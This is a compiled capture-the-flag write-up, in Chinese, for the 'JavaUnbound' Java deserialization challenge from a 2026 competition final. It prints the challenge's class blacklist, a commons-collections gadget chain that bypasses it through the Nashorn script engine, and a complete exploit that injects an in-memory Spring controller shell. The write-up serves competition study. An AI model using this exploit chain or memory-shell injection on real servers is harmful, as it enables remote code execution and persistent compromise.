---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）· 第十九届 CISCN 创新实践能力赛 · 总决赛
年份: 2026
阶段: 决赛
题目: JavaUnbound
方向: Web / Java 反序列化
来源: https://0d000721999.github.io/p/2026-ccb-final-wp ；http://c1oudfl0w0.github.io/blog/2026/04/28/CCB-3rd-决赛
抓取时间: 2026-12-13
完整度: 完整
---

# JavaUnbound（第三届长城杯总决赛 · 2026-04-28）

## 题面与附件

Java 8 反序列化题，附件 `JavaUnbound.zip`（见 `https://github.com/C1oudfL0w0/CTF_Repo_2026` 的
`第三届"长城杯"铁人三项赛 决赛/JavaUnbound.zip`）。项目带 **commons-collections 3.2.1** 依赖。

入口：

```java
@PostMapping("/")
public String deserialize(@RequestBody byte[] data)
```

请求体直接进 `new SafeObjectInputStream(...).readObject()`。

## 黑名单

```java
public class SafeObjectInputStream extends ObjectInputStream {
    private static final String[] blacklist = new String[]{
        "java.lang.Runtime",
        "java.lang.ProcessBuilder",
        "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl",
        "java.security.SignedObject",
        "com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet",
        "javax.management.remote.rmi.RMIConnector"
    };

    public SafeObjectInputStream(InputStream inputStream) throws IOException {
        super(inputStream);
    }

    protected Class<?> resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException {
        String className = desc.getName();
        for (String forbiddenPackage : blacklist) {
            if (className.startsWith(forbiddenPackage)) {
                throw new InvalidClassException("Unauthorized deserialization attempt", className);
            }
        }
        return super.resolveClass(desc);
    }
}
```

要点：黑名单是在 **`resolveClass` 里按前缀 `startsWith` 拦截**，只挡了 6 个类。
常见二次反序列化链（`SignedObject`、`RMIConnector`、`TemplatesImpl`、`AbstractTranslet`）全被点掉，
但 **`javax.script.ScriptEngineManager` 没有进黑名单** —— 这就是出口。

## 利用链

`ScriptEngineManager` → `newInstance()` → `getEngineByName("js")` → `eval(<JS 代码>)`。
Nashorn 的 `eval` 在 Java 8 里可以直接摸到 `java.lang.Runtime`（黑名单只挡了反序列化时
`resolveClass` 解析的类名，**不挡运行时通过反射/JS 引擎拿到的类**）。

用 `LazyMap` + `TiedMapEntry` 起 cc 链，`ConstantTransformer` 作为首环：

```java
Transformer[] transformers = new Transformer[]{
    new ConstantTransformer(ScriptEngineManager.class),
    // Class<T>.newInstance()，无参
    new InvokerTransformer("newInstance", new Class[]{}, new Object[]{}),
    // ScriptEngineManager.getEngineByName("js")
    new InvokerTransformer("getEngineByName", new Class[]{String.class}, new Object[]{"js"}),
    // ScriptEngine.eval(<payload>)
    new InvokerTransformer("eval", new Class[]{String.class}, new Object[]{"<JS 代码>"})
};
ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

HashMap<Object,Object> map = new HashMap<>();
Map<Object,Object> lazymap = LazyMap.decorate(map, new ConstantTransformer(1));
TiedMapEntry t = new TiedMapEntry(lazymap, "key");
HashMap<Object,Object> finalmap = new HashMap<>();
finalmap.put(t, "value");
lazymap.remove("key");           // 清掉 put 时触发的 key

Field f = LazyMap.class.getDeclaredField("factory");
f.setAccessible(true);
f.set(lazymap, chainedTransformer);   // 反射换回真正的链
byte[] bytes = serialize(finalmap);
```

单机验证用 `java.lang.Runtime.getRuntime().exec('calc')` 即可。

## 出网不通 → 打内存马

实测目标**不出网**（JNDI / 反连都收不到），所以不能靠外带，改打
**Spring Boot 2.6.0+ 的 controller 内存马**。在 JS 里用 cglib 的 `ReflectUtils.defineClass`
把预先编译好的 controller 字节码直接注册进当前 ClassLoader：

```java
new InvokerTransformer("eval", new Class[]{String.class}, new Object[]{
  "org.springframework.cglib.core.ReflectUtils.defineClass(" +
    "\"com.ezjava.controller.InjectToController\"," +
    "org.springframework.util.Base64Utils.decodeFromString(\"" + a + "\")," +
    "java.lang.Thread.currentThread().getContextClassLoader()" +
  ").newInstance()"
})
```

其中 `a` 是 controller 的字节码 Base64，用 javassist 现场生成：

```java
private static byte[] GenerateMemShell() throws Exception {
    ClassPool pool = ClassPool.getDefault();
    CtClass ctClass = pool.getCtClass("com.ezjava.controller.InjectToController");
    return ctClass.toBytecode();
}
```

完整 exp（作者原文，`com.ezjava.exp`）：

```java
package com.ezjava;

import javassist.ClassPool;
import javassist.CtClass;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.script.ScriptEngineManager;
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class exp {
    public static void main(String[] args) throws Exception {
        byte[] bytesa = GenerateMemShell();
        String a = Base64.getEncoder().encodeToString(bytesa);

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(ScriptEngineManager.class),
                new InvokerTransformer("newInstance", new Class[]{}, new Object[]{}),
                new InvokerTransformer("getEngineByName", new Class[]{String.class}, new Object[]{"js"}),
                new InvokerTransformer("eval", new Class[]{String.class}, new Object[]{
                        "org.springframework.cglib.core.ReflectUtils.defineClass(\"com.ezjava.controller.InjectToController\","
                       + "org.springframework.util.Base64Utils.decodeFromString(\"" + a + "\"),"
                       + "java.lang.Thread.currentThread().getContextClassLoader()).newInstance()"})
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap<Object, Object> map = new HashMap<>();
        Map<Object, Object> lazymap = LazyMap.decorate(map, new ConstantTransformer(1));
        TiedMapEntry t = new TiedMapEntry(lazymap, "key");
        HashMap<Object, Object> finalmap = new HashMap<>();
        finalmap.put(t, "value");
        lazymap.remove("key");
        Field f = LazyMap.class.getDeclaredField("factory");
        f.setAccessible(true);
        f.set(lazymap, chainedTransformer);
        byte[] bytes = serialize(finalmap);
        System.out.println(Base64.getEncoder().encodeToString(bytes));
    }

    private static byte[] GenerateMemShell() throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass ctClass = pool.getCtClass("com.ezjava.controller.InjectToController");
        return ctClass.toBytecode();
    }

    public static byte[] serialize(Object obj) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(out);
        oos.writeObject(obj);
        return out.toByteArray();
    }
}
```

## 关键结论

| 环节 | 结论 |
|---|---|
| 过滤位置 | `SafeObjectInputStream#resolveClass`，`className.startsWith(...)` 前缀匹配 |
| 被挡 | `Runtime`、`ProcessBuilder`、`TemplatesImpl`、`SignedObject`、`AbstractTranslet`、`RMIConnector` |
| 未挡 | `javax.script.ScriptEngineManager` → Nashorn `eval` |
| 出网 | 不通，改打 Spring Boot 2.6.0+ 内存马（cglib `ReflectUtils.defineClass`） |
| flag | 两位作者均未在公开题解中贴出字面值，**本整理不臆造** |

## 存疑 / 未获取

- 公开题解（0d000721999、c1oudfl0w0）都只写到"打通并拿到 shell / 内存马回连成功"，
  未给出 flag 字符串。
- 0d000721999 的原文标题为「2026 CCB Final WP」，c1oudfl0w0 的标题为「CCB 3rd 决赛」，
  两者描述的是同一场（2026-04-28 福州），题面与黑名单逐字一致。

## 参考

- <https://0d000721999.github.io/p/2026-ccb-final-wp>
- <http://c1oudfl0w0.github.io/blog/2026/04/28/CCB-3rd-%E5%86%B3%E8%B5%9B>
- 附件索引 <https://github.com/C1oudfL0w0/CTF_Repo_2026>
